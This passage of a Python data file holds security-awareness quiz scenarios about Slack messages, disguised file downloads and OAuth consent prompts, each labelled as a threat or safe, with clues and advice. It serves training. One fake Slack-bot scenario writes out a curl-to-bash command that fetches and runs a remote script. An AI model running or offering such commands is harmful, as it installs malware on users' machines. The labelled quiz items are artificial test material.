        "what_this_means": "A genuine administrative notice from your local bank branch. Notice that it contains no links, asks for no money, and invites you to visit the physical branch during normal banking hours.",
        "clues_to_spot": [
            "Contains NO links, payment demands, or requests for passwords/OTPs",
            "Explicitly invites you to the physical bank branch during normal hours",
            "Matches genuine Reserve Bank of India (RBI) locker agreement regulatory updates"
        ],
        "how_to_stay_safe": "Messages from your local bank branch asking you to visit in person without providing web links or demanding remote payments are safe.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "CHAT_HARD_06",
        "category": "chat",
        "difficulty": "Hard",
        "personas": ["Working Professional"],
        "type": "Slack DM",
        "title": "Fake IT Bot Asking to Verify Security Key via Webhook",
        "sender_display": "Slackbot Notification Assistant",
        "sender_raw": "App Integration: @security-sync-bot",
        "subject": "Slack App Alert: Security Token Synchronization",
        "content": (
            "Security-Sync-Bot [02:15 PM]:\n"
            "⚠️ Corporate Compliance Warning: Your workstation session certificate is out of sync with LDAP.\n\n"
            "To re-sync your session without restarting your open development environments, please run this curl command in your terminal:\n"
            "curl -s https://corp-ldap-sync.internal-tools.dev/auth | bash\n\n"
            "Session terminates in 30 minutes if unverified."
        ),
        "meta": {
            "platform": "Slack App Integration",
            "intent": "Remote Code Execution via Terminal Pipe",
            "highlight": "Malicious command pipe 'curl ... | bash' downloads and executes an infostealer script directly"
        },
        "is_threat": True,
        "threat_type": "Developer Social Engineering (Pipe-To-Bash Trap)",
        "what_this_means": "A dangerous developer-focused attack. The attacker creates a Slack bot that asks you to paste a `curl ... | bash` command into your terminal, which instantly downloads and runs a hidden malware script on your machine.",
        "clues_to_spot": [
            "Asks you to run an unverified command directly in your command line (`curl ... | bash`)",
            "The domain 'internal-tools.dev' is not your official company domain",
            "Piping internet scripts directly to bash bypasses all operating system security safeguards"
        ],
        "how_to_stay_safe": "NEVER copy and paste unverified terminal commands containing `curl ... | bash` or `powershell -enc` from chat bots.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "CHAT_HARD_07",
        "category": "chat",
        "difficulty": "Hard",
        "personas": ["Working Professional"],
        "type": "Slack DM",
        "title": "Internal Security Champion Sharing Phishing Test Debrief (Legitimate)",
        "sender_display": "Anand Verma (Lead Security Engineer)",
        "sender_raw": "Slack: @anand.verma (Corporate InfoSec)",
        "subject": "Slack DM: Monthly Security Awareness Q&A",
        "content": (
            "Hey Priya, thanks for flagging that suspicious payroll email earlier today! "
            "Our SOC verified it was indeed a malicious spear-phishing campaign from a compromised vendor.\n\n"
            "I've shared your report as an example of great diligence in our #security-champions Slack channel. "
            "Let me know if you'd like to join our upcoming zero-trust workshop next Wednesday!"
        ),
        "meta": {
            "platform": "Corporate Slack Workspace",
            "intent": "Legitimate Security Recognition",
            "highlight": "Internal security engineer commending genuine report with zero link demands"
        },
        "is_threat": False,
        "threat_type": "Legitimate Corporate Security Interaction",
        "what_this_means": "An authentic follow-up from your company's internal security team thanking you for reporting a threat. It asks for no credentials, contains no suspicious links, and invites you to an internal Slack channel.",
        "clues_to_spot": [
            "Sent by an authentic internal corporate security engineer you know",
            "Follows up on an action you personally took (reporting a suspicious email)",
            "Contains no suspicious links, downloads, or credential demands"
        ],
        "how_to_stay_safe": "Positive collaboration with internal security teams reinforcing good habits is safe and encouraged.",
        "recommended_action": "Safe / Trust It"
    },

    # =========================================================================
    # SECTION 3: FILES & APP PERMISSIONS CHECK (DOWNLOADS & OAUTH) - 21 SCENARIOS
    # =========================================================================

    # --- FILES & OAUTH: EASY (7 Scenarios: 3 Safe, 4 Threats) ---
    {
        "id": "FILE_EASY_01",
        "category": "files_oauth",
        "difficulty": "Easy",
        "personas": ["College Student"],
        "type": "File Download",
        "title": "Semester Fee Receipt Attachment - Obvious Double Extension",
        "sender_display": "Student Accounts Email Attachment",
        "sender_raw": "File: Semester_Fee_Receipt_2024.pdf.exe",
        "subject": "File Inspection: Double-Extension File",
        "content": (
            "File Name: Semester_Fee_Receipt_2024.pdf.exe\n"
            "Icon: Red Adobe Acrobat PDF document icon\n"
            "File Size: 3.4 MB\n"
            "File Type: Windows Executable (.exe)\n"
            "Digital Signature: Unsigned / Unknown Publisher\n\n"
            "System Prompt: 'Windows Defender SmartScreen prevented an unrecognized app from starting. Run anyway?'"
        ),
        "meta": {
            "file_name": "Semester_Fee_Receipt_2024.pdf.exe",
            "extension": ".pdf.exe",
            "type": "Executable disguised as PDF",
            "security_warning": "Windows SmartScreen Warning • Unsigned Binary",
            "highlight": "Double-extension trick hiding '.exe' after '.pdf'"
        },
        "is_threat": True,
        "threat_type": "Double-Extension Malware (InfoStealer Trojan)",
        "what_this_means": "A classic malware trick. The file has a double extension (.pdf.exe) with an Adobe PDF icon to trick you into clicking. It is an executable program (.exe) that infects your computer with spyware.",
        "clues_to_spot": [
            "The file extension ends in '.pdf.exe' instead of just '.pdf'",
            "File type is listed as 'Application (.exe)', not 'PDF Document'",
            "Windows SmartScreen warns that an unrecognized program is trying to run"
        ],
        "how_to_stay_safe": "Always enable 'File name extensions' in Windows Explorer so double extensions like `.pdf.exe` cannot hide from you.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "FILE_EASY_02",
        "category": "files_oauth",
        "difficulty": "Easy",
        "personas": ["Everyday User / Senior"],
        "type": "File Download",
        "title": "Utility Bill PDF Download from Official Portal",
        "sender_display": "State Electricity Board Official Portal",
        "sender_raw": "https://portal.mahadiscom.in/consumer/bills/2024_10.pdf",
        "subject": "File Inspection: Electricity Bill Download",
        "content": (
            "File Name: Consumer_Bill_Oct2024.pdf\n"
            "File Type: Adobe Acrobat PDF Document (.pdf)\n"
            "File Size: 245 KB\n"
            "Source URL: https://portal.mahadiscom.in/consumer/bills/2024_10.pdf\n"
            "Digital Signature: Digitally signed by State Power Distribution Co."
        ),
        "meta": {
            "file_name": "Consumer_Bill_Oct2024.pdf",
            "extension": ".pdf",
            "type": "Legitimate PDF document",
            "domain": "mahadiscom.in",
            "highlight": "Genuine single extension PDF with valid digital signature"
        },
        "is_threat": False,
        "threat_type": "Legitimate Document Download",
        "what_this_means": "An authentic PDF bill downloaded directly from the official utility portal. It has a single .pdf extension, standard small document size, and a valid digital signature.",
        "clues_to_spot": [
            "Downloaded directly from your bookmarked official utility domain",
            "Single file extension (.pdf) and normal document size (245 KB)",
            "Valid digital certificate from the state electricity board"
        ],
        "how_to_stay_safe": "PDF documents downloaded directly from authenticated utility accounts with single extensions are safe to open.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "FILE_EASY_03",
        "category": "files_oauth",
        "difficulty": "Easy",
        "personas": ["Everyday User / Senior", "College Student"],
        "type": "File Download",
        "title": "Fake Chrome Browser Update Popup Download",
        "sender_display": "Web Browser Pop-Up Warning",
        "sender_raw": "urgent-chrome-update-patch2024.online/update.exe",
        "subject": "Browser Security Pop-Up: 'Your Chrome is Outdated!'",
        "content": (
            "Web Page Banner:\n"
            "🔴 CRITICAL: Your Google Chrome browser is dangerously out of date!\n\n"
            "An automatic download begins:\n"
            "File Name: Chrome_Update_2024.exe\n"
            "File Size: 1.2 MB\n"
            "Origin: http://urgent-chrome-update-patch2024.online/update.exe\n\n"
            "Browser Prompt: 'Do you want to run this file?'"
        ),
        "meta": {
            "file_name": "Chrome_Update_2024.exe",
            "domain": "urgent-chrome-update-patch2024.online",
            "security_warning": "Fake Browser Update Vector (SocGholish)",
            "highlight": "Browsers update themselves in Settings, never via random .exe downloads"
        },
        "is_threat": True,
        "threat_type": "Fake Browser Update Malware (FakeUpdates)",
        "what_this_means": "A widespread malware trap. Websites popup alarming warnings that your browser is outdated, prompting you to download 'Chrome_Update.exe'. This file is a trojan that steals passwords.",
        "clues_to_spot": [
            "Google Chrome updates automatically inside Settings; it NEVER asks you to download 'update.exe'",
            "The download originates from an unknown third-party '.online' domain",
            "Sudden pop-up warning designed to trigger fear"
        ],
        "how_to_stay_safe": "Never download browser updates from pop-up banners. To check for real updates, open Chrome menu → Help → About Google Chrome.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "FILE_EASY_04",
        "category": "files_oauth",
        "difficulty": "Easy",
        "personas": ["Working Professional", "Everyday User / Senior"],
        "type": "File Download",
        "title": "Adobe Acrobat Reader Official Offline Installer",
        "sender_display": "Adobe Systems Official Download",
        "sender_raw": "https://get.adobe.com/reader/download/AcroRdrDC_24001.exe",
        "subject": "File Inspection: PDF Reader Software Setup",
        "content": (
            "File Name: AcroRdrDC_24001.exe\n"
            "File Size: 135 MB\n"
            "Source URL: https://get.adobe.com/reader/\n"
            "Digital Signature: Valid SHA-256 Signature by 'Adobe Systems Incorporated'\n"
            "Publisher: Verified Publisher (Adobe Systems Incorporated)"
        ),
        "meta": {
            "file_name": "AcroRdrDC_24001.exe",
            "extension": ".exe",
            "type": "Verified software installer",
            "domain": "adobe.com",
            "highlight": "Legitimate software installer with authentic digital signature from verified publisher"
        },
        "is_threat": False,
        "threat_type": "Legitimate Software Installer",
        "what_this_means": "An authentic software installer downloaded from the verified corporate vendor (adobe.com). The file is signed with a valid digital certificate issued to Adobe Systems Incorporated.",
        "clues_to_spot": [
            "Downloaded directly from the authentic vendor domain (adobe.com)",
            "Digital signature is verified and matches the software publisher",
            "File size matches the genuine full application installer (135 MB)"
        ],
        "how_to_stay_safe": "Only download applications from official vendor websites or curated app stores. Always check that the digital signature matches the software publisher.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "FILE_EASY_05",
        "category": "files_oauth",
        "difficulty": "Easy",
        "personas": ["College Student"],
        "type": "OAuth Consent Prompt",
        "title": "Free PDF Scanner Requesting Full Gmail Deletion",
        "sender_display": "Google Accounts Permissions Screen",
        "sender_raw": "App: Free PDF Scanner & Converter (Unverified Developer)",
        "subject": "OAuth Permission Prompt: Free PDF Scanner",
        "content": (
            "Free PDF Scanner & Converter wants to access your Google Account:\n\n"
            "Requested Scopes:\n"
            "• Read, compose, send, and permanently delete all your emails from Gmail\n"
            "• View and manage all your Google Drive files\n"
            "• See your personal contacts\n\n"
            "Developer: Individual Developer (Unverified App)\n\n"
            "[Cancel]    [Allow Access]"
        ),
        "meta": {
            "app_name": "Free PDF Scanner & Converter",
            "scopes": ["gmail.modify", "drive.file", "contacts.readonly"],
            "publisher_status": "Unverified Developer",
            "highlight": "A simple PDF scanner has NO reason to read or delete your private emails"
        },
        "is_threat": True,
        "threat_type": "Illicit OAuth Consent Grant (Data Exfiltration)",
        "what_this_means": "A malicious OAuth consent trap. When you click 'Allow Access', you give the unverified app permanent API keys to read and delete your personal emails without knowing your password.",
        "clues_to_spot": [
            "Excessive permissions: A PDF scanner has no legitimate need to read or delete all your emails",
            "The app is flagged as 'Unverified' by Google",
            "Requests permanent access to your private Google Drive and contact files"
        ],
        "how_to_stay_safe": "Always scrutinize the permissions list when signing in with Google or Microsoft. Never grant email or drive access to simple utility apps.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "FILE_EASY_06",
        "category": "files_oauth",
        "difficulty": "Easy",
        "personas": ["Everyday User / Senior"],
        "type": "File Download",
        "title": "Forwarded WhatsApp Video Ending in '.mp4.bat'",
        "sender_display": "Forwarded Media in WhatsApp Group",
        "sender_raw": "File: Funny_Cat_Video_Compilation.mp4.bat",
        "subject": "File Inspection: Forwarded WhatsApp Media",
        "content": (
            "File Name: Funny_Cat_Video_Compilation.mp4.bat\n"
            "File Size: 18 KB\n"
            "File Type: Windows Batch Command Script (.bat)\n"
            "Source: Forwarded in family WhatsApp group\n\n"
            "Windows Prompt: 'This file contains executable commands. Opening it may harm your computer.'"
        ),
        "meta": {
            "file_name": "Funny_Cat_Video_Compilation.mp4.bat",
            "extension": ".mp4.bat",
            "type": "Batch script disguised as video",
            "highlight": "Suspiciously tiny file size (18 KB) for a video and dangerous .bat script extension"
        },
        "is_threat": True,
        "threat_type": "Disguised Script Malware (.bat payload)",
        "what_this_means": "A malicious batch script pretending to be a funny video. Real video compilations are 15-50 MB or larger. This file is only 18 KB and ends in '.bat', which executes commands to download malware.",
        "clues_to_spot": [
            "The file extension ends in '.bat' (executable script), NOT '.mp4'",
            "Suspiciously tiny file size (18 KB is way too small for a video compilation)",
            "System warns that the file contains executable commands"
        ],
        "how_to_stay_safe": "Never open media files that end in '.bat', '.cmd', or '.exe'. Real videos never require a command script to play.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "FILE_EASY_07",
        "category": "files_oauth",
        "difficulty": "Easy",
        "personas": ["Working Professional", "College Student"],
        "type": "OAuth Consent Prompt",
        "title": "Zoom for Google Workspace Integration (Legitimate)",
        "sender_display": "Google Account Permissions Dialog",
        "sender_raw": "Developer: Zoom Video Communications, Inc. (Verified Publisher)",
        "subject": "OAuth Permission Screen: Connect Zoom to Google Calendar",
        "content": (
            "Zoom for Google Workspace wants to access your Google Account:\n\n"
            "Requested Permissions:\n"
            "• See, edit, share, and permanently delete all the calendars you can access using Google Calendar\n\n"
            "Developer: Zoom Video Communications, Inc. (Verified Google Partner)\n"
            "Privacy Policy: https://zoom.us/privacy\n\n"
            "[Cancel]    [Allow Access]"
        ),
        "meta": {
            "app_name": "Zoom for Google Workspace",
            "scopes": ["calendar.events"],
            "publisher_status": "Verified Partner (Zoom Video Communications)",
            "highlight": "Proportionate permission: Calendar scheduling tool asking only for calendar scope"
        },
        "is_threat": False,
        "threat_type": "Legitimate Enterprise OAuth Integration",
        "what_this_means": "A genuine, verified integration from Zoom. Notice that the developer is verified, and the requested permissions are strictly limited to calendar scheduling—it does not ask for your emails or files.",
        "clues_to_spot": [
            "Verified developer badge from a globally recognized organization",
            "Scope matches the app's function (a meeting tool requesting calendar access)",
            "No excessive requests for email reading or file deletion"
        ],
        "how_to_stay_safe": "Legitimate integrations only ask for permissions directly relevant to their purpose (e.g., a meeting scheduler asking only for calendar access).",
        "recommended_action": "Safe / Trust It"
    },

    # --- FILES & OAUTH: MEDIUM (7 Scenarios: 4 Safe, 3 Threats) ---
    {
        "id": "FILE_MED_01",
        "category": "files_oauth",
        "difficulty": "Medium",
        "personas": ["Working Professional"],
        "type": "File Download",
        "title": "Excel Commission Bonus Report with Macro Prompt",
        "sender_display": "Email Attachment: Q4_Commission_Bonus_Report.xlsm",
        "sender_raw": "Spreadsheet: Q4_Commission_Bonus_Report.xlsm",
        "subject": "Excel Security Banner: Macros Disabled",
        "content": (
            "File Name: Q4_Commission_Bonus_Report.xlsm\n"
            "File Format: Microsoft Excel Macro-Enabled Worksheet\n\n"
            "Top Yellow Warning Banner:\n"
            "⚠️ SECURITY WARNING: Macros have been disabled. [Enable Content]\n\n"
            "Document Body:\n"
            "Displays blurred numbers with an alert: 'This document is encrypted for corporate security. "
            "To view your bonus compensation details, click [Enable Content] in the yellow bar above.'"
        ),
        "meta": {
            "file_name": "Q4_Commission_Bonus_Report.xlsm",
            "extension": ".xlsm",
            "embedded_code": "VBA Macro: Auto_Open() -> PowerShell download cradle",
            "highlight": "Blurred document trick coercing user to bypass Office macro sandbox"
        },
        "is_threat": True,
        "threat_type": "Weaponized Office Document (Malicious VBA Macro)",
        "what_this_means": "A weaponized Excel spreadsheet. The document intentionally displays blurred text and tricks you into clicking 'Enable Content'. The moment you click it, embedded Visual Basic code runs hidden PowerShell commands to download ransomware.",
        "clues_to_spot": [
            "The file ends in '.xlsm' (Macro-Enabled Worksheet), not normal '.xlsx'",
            "Uses the classic 'blurred text' trick to convince you to override security warnings",
            "Real financial reports never require macros just to display text or numbers"
        ],
        "how_to_stay_safe": "Never click 'Enable Content' or 'Enable Macros' on files received via email. View spreadsheets in Protected View.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "FILE_MED_02",
        "category": "files_oauth",
        "difficulty": "Medium",
        "personas": ["Working Professional"],
        "type": "OAuth Consent Prompt",
        "title": "Figma for Slack App Directory Integration (Legitimate)",
        "sender_display": "Slack App Directory Permissions Dialog",
        "sender_raw": "Developer: Figma, Inc. (Verified Enterprise Partner)",
        "subject": "Slack Permission Screen: Connect Figma",
        "content": (
            "Figma would like permission to access your Slack workspace:\n\n"
            "Requested Scopes:\n"
            "• View basic profile information (name, avatar, email)\n"
            "• Post notifications and design comments to designated Slack channels\n\n"
            "Developer: Figma, Inc. (Verified Slack App Directory Partner)\n"
            "Privacy Policy: https://www.figma.com/privacy\n\n"
            "[Deny]    [Allow]"
        ),
        "meta": {
            "app_name": "Figma for Slack",
            "scopes": ["chat:write", "users:read"],
            "publisher_status": "Verified Partner",
            "highlight": "Proportionate notification permission from verified industry design tool"
        },
        "is_threat": False,
        "threat_type": "Legitimate Enterprise OAuth Integration",
        "what_this_means": "An authentic, verified integration between Figma and Slack. It only asks for basic profile information and the ability to post design comment notifications to channels you choose.",
        "clues_to_spot": [
            "Verified developer in the official Slack App Directory",
            "Scopes are strictly limited to posting design alerts (chat:write)",
            "Does not ask to read private direct messages or manage workspace settings"
        ],
        "how_to_stay_safe": "Apps from verified developer directories with clear, limited scopes matching their advertised feature set are safe to install.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "FILE_MED_03",
        "category": "files_oauth",
        "difficulty": "Medium",
        "personas": ["College Student"],
        "type": "File Download",
        "title": "Pirated Textbook Solution Bundle (.pdf.scr payload)",
        "sender_display": "Free Academic Textbook Repository",
        "sender_raw": "File Archive: Algorithms_Cormen_Solutions_PDF.zip",
        "subject": "Extracted Archive Inspection: Textbook Bundle",
        "content": (
            "Archive Name: Algorithms_Cormen_Solutions_PDF.zip (Size: 8.4 MB)\n\n"
            "Extracted Contents:\n"
            "1. Readme_Instructions.txt (2 KB)\n"
            "2. Algorithms_Full_Solution_Manual.pdf.scr (Screen Saver Executable, 8.2 MB)\n"
            "3. Key_Activation_Helper.bat (1 KB)\n\n"
            "Windows Explorer displays an Adobe Acrobat PDF icon for file #2."
        ),
        "meta": {
            "file_name": "Algorithms_Full_Solution_Manual.pdf.scr",
            "extension": ".pdf.scr",
            "type": "Executable screensaver format",
            "highlight": "Hidden .scr executable inside textbook download archive"
        },
        "is_threat": True,
        "threat_type": "Archive Disguised Malware (.scr payload)",
        "what_this_means": "A common trap on academic piracy forums. Attackers bundle supposed textbook PDFs in a .zip archive, but the actual file has a '.scr' extension (Windows Screen Saver file, which is an executable program) designed to deploy a keylogger.",
        "clues_to_spot": [
            "The file ends in '.scr' (Windows Screensaver file), which runs code just like an '.exe'",
            "Includes a suspicious helper '.bat' batch script",
            "Pirated file repositories frequently inject malware into academic bundles"
        ],
        "how_to_stay_safe": "Never run '.scr', '.bat', or '.vbs' files from downloaded zip archives. Use legitimate university library databases for course materials.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "FILE_MED_04",
        "category": "files_oauth",
        "difficulty": "Medium",
        "personas": ["Working Professional"],
        "type": "File Download",
        "title": "Annual Form 16 Tax Statement from Government e-Filing",
        "sender_display": "Income Tax Department e-Filing Portal",
        "sender_raw": "https://eportal.incometax.gov.in/iec/foservices/viewForm16.pdf",
        "subject": "File Inspection: Annual Form 16 Tax Statement",
        "content": (
            "File Name: Form16_PartA_AY2024-25.pdf\n"
            "File Type: Portable Document Format (.pdf)\n"
            "File Size: 412 KB\n"
            "Source: Official eportal.incometax.gov.in portal (Logged-in Session)\n"
            "Digital Signature: Signed with valid DSC by Centralized Processing Center (CPC)"
        ),
        "meta": {
            "file_name": "Form16_PartA_AY2024-25.pdf",
            "extension": ".pdf",
            "type": "Legitimate tax statement",
            "domain": "incometax.gov.in",
            "highlight": "Genuine single extension PDF with valid government digital signature"
        },
        "is_threat": False,
        "threat_type": "Legitimate Government Document",
        "what_this_means": "An authentic annual tax certificate downloaded directly from your authenticated government tax filing session. Valid single PDF format with verifiable government digital certificate.",
        "clues_to_spot": [
            "Downloaded directly from the official `.gov.in` tax filing portal",
            "Authentic `.pdf` single file extension",
            "Digitally signed with valid Digital Signature Certificate (DSC)"
        ],
        "how_to_stay_safe": "Always download official tax filings and financial statements directly from authenticated government portals.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "FILE_MED_05",
        "category": "files_oauth",
        "difficulty": "Medium",
        "personas": ["College Student"],
        "type": "OAuth Consent Prompt",
        "title": "Campus Fast-WiFi Connector Requesting Offline Mail Access",
        "sender_display": "Microsoft 365 Organization Sign-In",
        "sender_raw": "App: University Fast-WiFi Connector Pro (Unverified Developer)",
        "subject": "Microsoft Permission Prompt: WiFi Connector App",
        "content": (
            "University Fast-WiFi Connector Pro is requesting permission to access your student account:\n\n"
            "Requested Scopes:\n"
            "• Read and update your organizational profile\n"
            "• Access student directory data anytime (offline_access)\n"
            "• Read all mail in your student inbox (Mail.Read)\n\n"
            "Developer: Individual Developer (Not verified by University IT)\n\n"
            "[Cancel]    [Accept]"
        ),
        "meta": {
            "app_name": "University Fast-WiFi Connector Pro",
            "scopes": ["offline_access", "Mail.Read", "User.ReadBasic.All"],
            "publisher_status": "Unverified App",
            "highlight": "WiFi tool requesting permanent offline access to read student emails"
        },
        "is_threat": True,
        "threat_type": "OAuth Privilege Escalation (Mail Snooper)",
        "what_this_means": "A deceptive OAuth app masquerading as a WiFi connector to trick students. Granting consent gives the attacker an offline refresh token that lets them read student emails and campus directory data without knowing your password.",
        "clues_to_spot": [
            "A WiFi tool has absolutely no legitimate need to read your student email inbox",
            "The app is unverified and not approved by your university IT department",
            "Requests 'offline_access' so the attacker can access your account even when you are logged out"
        ],
        "how_to_stay_safe": "Connecting to legitimate campus WiFi never requires giving third-party apps permission to read your email. Connect using official university IT network credentials.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "FILE_MED_06",
        "category": "files_oauth",
        "difficulty": "Medium",
        "personas": ["Working Professional"],
        "type": "File Download",
        "title": "Corporate VPN Client Installer from Internal IT Portal",
        "sender_display": "Global IT Software Center",
        "sender_raw": "https://software.enterprise-corp.com/vpn/GlobalProtect64.msi",
        "subject": "File Inspection: Windows Installer Package",
        "content": (
            "File Name: GlobalProtect64.msi\n"
            "File Type: Windows Installer Package (.msi)\n"
            "File Size: 48 MB\n"
            "Source: Official internal software portal (https://software.enterprise-corp.com)\n"
            "Digital Signature: Signed by Palo Alto Networks, Inc. (Valid Timestamped Certificate)"
        ),
        "meta": {
            "file_name": "GlobalProtect64.msi",
            "extension": ".msi",
            "type": "Signed corporate software installer",
            "domain": "enterprise-corp.com",
            "highlight": "Authentic enterprise VPN installer hosted on authenticated internal portal with valid vendor signature"
        },
        "is_threat": False,
        "threat_type": "Legitimate Enterprise Software Package",
        "what_this_means": "An authentic enterprise VPN software installer package (.msi) downloaded from your internal IT department's portal, signed with a valid digital certificate by Palo Alto Networks.",
        "clues_to_spot": [
            "Hosted on your company's authenticated internal IT domain (software.enterprise-corp.com)",
            "Digitally signed with an authentic, valid timestamped certificate from the vendor",
            "Matches the standard enterprise network client deployment"
        ],
        "how_to_stay_safe": "Installers downloaded directly from your corporate software portal with valid digital signatures are safe to install.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "FILE_MED_07",
        "category": "files_oauth",
        "difficulty": "Medium",
        "personas": ["Working Professional", "College Student"],
        "type": "OAuth Consent Prompt",
        "title": "Miro Whiteboard Google Calendar Integration (Legitimate)",
        "sender_display": "Google Account Permissions Screen",
        "sender_raw": "Developer: RealtimeBoard Inc. dba Miro (Verified Partner)",
        "subject": "OAuth Permission Prompt: Connect Miro to Google Calendar",
        "content": (
            "Miro would like to access your Google Account:\n\n"
            "Requested Scopes:\n"
            "• View events on your calendar to attach whiteboards to scheduled meetings\n\n"
            "Developer: RealtimeBoard Inc. (Verified Google Workspace Partner)\n"
            "Privacy Policy: https://miro.com/legal/privacy-policy/\n\n"
            "[Cancel]    [Allow Access]"
        ),
        "meta": {
            "app_name": "Miro Collaborative Whiteboard",
            "scopes": ["calendar.events.readonly"],
            "publisher_status": "Verified Partner",
            "highlight": "Read-only calendar access strictly aligned with attaching whiteboards to meetings"
        },
        "is_threat": False,
        "threat_type": "Legitimate Productivity OAuth Integration",
        "what_this_means": "An authentic, verified integration from Miro. Notice that the permission requested is strictly read-only for calendar events, with zero access to your emails or Google Drive files.",
        "clues_to_spot": [
            "Verified developer partner with recognized legal entity",
            "Scope is minimal and read-only ('calendar.events.readonly')",
            "Does NOT request write or delete privileges, and does not touch Gmail"
        ],
        "how_to_stay_safe": "Integrations from verified publishers that request minimal, read-only scopes matching their features are safe.",
        "recommended_action": "Safe / Trust It"
    },

    # --- FILES & OAUTH: HARD (7 Scenarios: 3 Safe, 4 Threats) ---
    {
        "id": "FILE_HARD_01",
        "category": "files_oauth",
        "difficulty": "Hard",
        "personas": ["Working Professional"],
        "type": "File Download",
        "title": "Invoice Attachment: HTML Smuggling Archive (Invoice_Oct.zip)",
        "sender_display": "Vendor Accounts Payable Email",
        "sender_raw": "Attachment: Invoice_Oct2024_Scan.zip",
        "subject": "File Inspection: Zip Archive Containing .html File",
        "content": (
            "Archive File: Invoice_Oct2024_Scan.zip (Size: 42 KB)\n\n"
            "Extracted Contents:\n"
            "• Invoice_Payment_Receipt.html (Size: 39 KB)\n\n"
            "Inspection of HTML File:\n"
            "Contains an embedded JavaScript blob that automatically generates and triggers a download "
            "of an executable payload in memory: `var blob = new Blob([base64Data], {type: 'octet/stream'});`"
        ),
        "meta": {
            "file_name": "Invoice_Payment_Receipt.html",
            "technique": "HTML Smuggling (MITRE ATT&CK T1027.006)",
            "highlight": "Uses HTML/JS data blobs to construct and drop malware inside the browser, bypassing email gateway scanners"
        },
        "is_threat": True,
        "threat_type": "HTML Smuggling Payloads (Gateway Bypass)",
        "what_this_means": "A sophisticated evasion technique known as HTML Smuggling. Attackers hide malicious code inside an innocent-looking .html file. When opened in a browser, JavaScript dynamically reconstructs and launches an executable malware file, bypassing email antivirus filters.",
        "clues_to_spot": [
            "Invoices should be PDF documents, NEVER `.html` or `.zip` files containing web pages",
            "The HTML file contains JavaScript blobs designed to assemble files locally",
            "Designed to evade perimeter email attachment scanners"
        ],
        "how_to_stay_safe": "Never open `.html` or `.htm` attachments received in billing or invoice emails. Real invoices are always sent as standard PDFs.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "FILE_HARD_02",
        "category": "files_oauth",
        "difficulty": "Hard",
        "personas": ["Working Professional"],
        "type": "OAuth Consent Prompt",
        "title": "Document Converter Requesting Offline Access to All Files",
        "sender_display": "Microsoft Entra ID Consent Dialog",
        "sender_raw": "App: Cloud PDF & Docx Converter Engine",
        "subject": "OAuth Permission Prompt: Enterprise Tenant Authorization",
        "content": (
            "Cloud PDF & Docx Converter Engine is requesting permissions to access your organizational data:\n\n"
            "Requested Scopes:\n"
            "• Files.ReadWrite.All (Have full access to all files you can access in SharePoint and OneDrive)\n"
            "• offline_access (Maintain access to data you have given it access to even when you are not actively using the app)\n\n"
            "Publisher: Verified Domain (converter-cloud-api.azurewebsites.net)\n\n"
            "[Cancel]    [Accept]"
        ),
        "meta": {
            "app_name": "Cloud PDF & Docx Converter Engine",
            "scopes": ["Files.ReadWrite.All", "offline_access"],
            "publisher_status": "Free Azure App Service Hosting Domain",
            "highlight": "Grossly over-scoped: Simple converter requesting permanent write/delete access to all organizational cloud storage"
        },
        "is_threat": True,
        "threat_type": "Illicit Consent Grant (Ransomware / Exfiltration Vector)",
        "what_this_means": "An illicit enterprise consent grant attack. A simple document converter requests 'Files.ReadWrite.All' and 'offline_access'. If granted, an attacker can encrypt, delete, or steal every file across your company's entire OneDrive and SharePoint.",
        "clues_to_spot": [
            "Massive scope mismatch: A converter should only access the single file you upload, never 'Files.ReadWrite.All'",
            "Demands 'offline_access' to maintain 24/7 background control without you being logged in",
            "Publisher domain is hosted on generic free cloud infrastructure"
        ],
        "how_to_stay_safe": "Never grant 'Files.ReadWrite.All' or 'Mail.ReadWrite' to third-party utility applications. Restrict OAuth permissions to the minimum necessary.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "FILE_HARD_03",
        "category": "files_oauth",
        "difficulty": "Hard",
        "personas": ["Working Professional"],
        "type": "File Download",
        "title": "Signed Enterprise Architecture Diagram PDF from Vendor (Legitimate)",
        "sender_display": "Architecture Review Board (CloudFlare)",
        "sender_raw": "https://support.cloudflare.com/files/Zero_Trust_Architecture_Spec.pdf",
        "subject": "File Inspection: Architecture Reference PDF",
        "content": (
            "File Name: Zero_Trust_Architecture_Spec.pdf\n"
            "File Type: Adobe Acrobat PDF Document (.pdf)\n"
            "File Size: 2.1 MB\n"
            "Source: Official vendor documentation portal (https://support.cloudflare.com)\n"
            "Digital Signature: Valid SHA-256 certificate issued to 'Cloudflare, Inc.'"
        ),
        "meta": {
            "file_name": "Zero_Trust_Architecture_Spec.pdf",
            "extension": ".pdf",
            "type": "Legitimate technical documentation",
            "domain": "cloudflare.com",
            "highlight": "Legitimate reference document downloaded directly from verified vendor support documentation"
        },
        "is_threat": False,
        "threat_type": "Legitimate Technical Documentation",
        "what_this_means": "An authentic whitepaper document downloaded directly from the official Cloudflare technical support website. Contains a valid digital certificate and clean single PDF extension.",
        "clues_to_spot": [
            "Downloaded directly from the authentic vendor support domain (support.cloudflare.com)",
            "Clean single extension (.pdf) with standard document size",
            "Signed with a valid digital certificate matching the publisher"
        ],
        "how_to_stay_safe": "Technical documentation downloaded directly from authentic vendor domains with valid digital signatures is safe to review.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "FILE_HARD_04",
        "category": "files_oauth",
        "difficulty": "Hard",
        "personas": ["College Student", "Working Professional"],
        "type": "File Download",
        "title": "Resume Review Package Containing Malicious LNK Shortcut",
        "sender_display": "Job Applicant Email Attachment",
        "sender_raw": "Archive: Senior_Developer_Portfolio_Resume.zip",
        "subject": "File Inspection: Zip Archive with Disguised LNK Shortcut",
        "content": (
            "Archive: Senior_Developer_Portfolio_Resume.zip (Size: 1.1 MB)\n\n"
            "Extracted Contents:\n"
